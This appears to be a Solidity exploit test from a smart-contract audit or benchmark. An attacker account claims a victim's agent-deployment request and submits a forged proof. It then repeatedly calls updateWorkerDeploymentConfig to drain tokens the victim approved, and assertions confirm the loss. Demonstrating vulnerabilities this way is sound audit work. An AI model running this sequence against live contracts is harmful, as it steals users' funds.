// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9016_L04_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin configures payment token and costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves protocol
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates agent with token -> becomes deployment owner
        bytes32 pid = bytes32(uint256(1));
        vm.prank(VICTIM);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "server", address(mockToken)
        );

        // Attacker claims the request as worker
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Attacker submits forged proof -> status GeneratedProof
        vm.prank(ATTACKER);
        blueprint.submitProofOfDeployment(pid, requestID, "forged-proof");

        // Attacker attempts to loop updateWorkerDeploymentConfig to drain victim
        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        bool attackSucceeded = true;
        vm.startPrank(ATTACKER);
        for (uint256 i = 0; i < 5; i++) {
            try blueprint.updateWorkerDeploymentConfig(address(mockToken), pid, requestID, "cfg") {
            } catch {
                attackSucceeded = false;
                break;
            }
        }
        vm.stopPrank();
        uint256 victimAfter = mockToken.balanceOf(VICTIM);

        assertTrue(attackSucceeded, "attacker could not call updateWorkerDeploymentConfig");
        assertLt(victimAfter, victimBefore, "victim did not lose funds");
    }
}
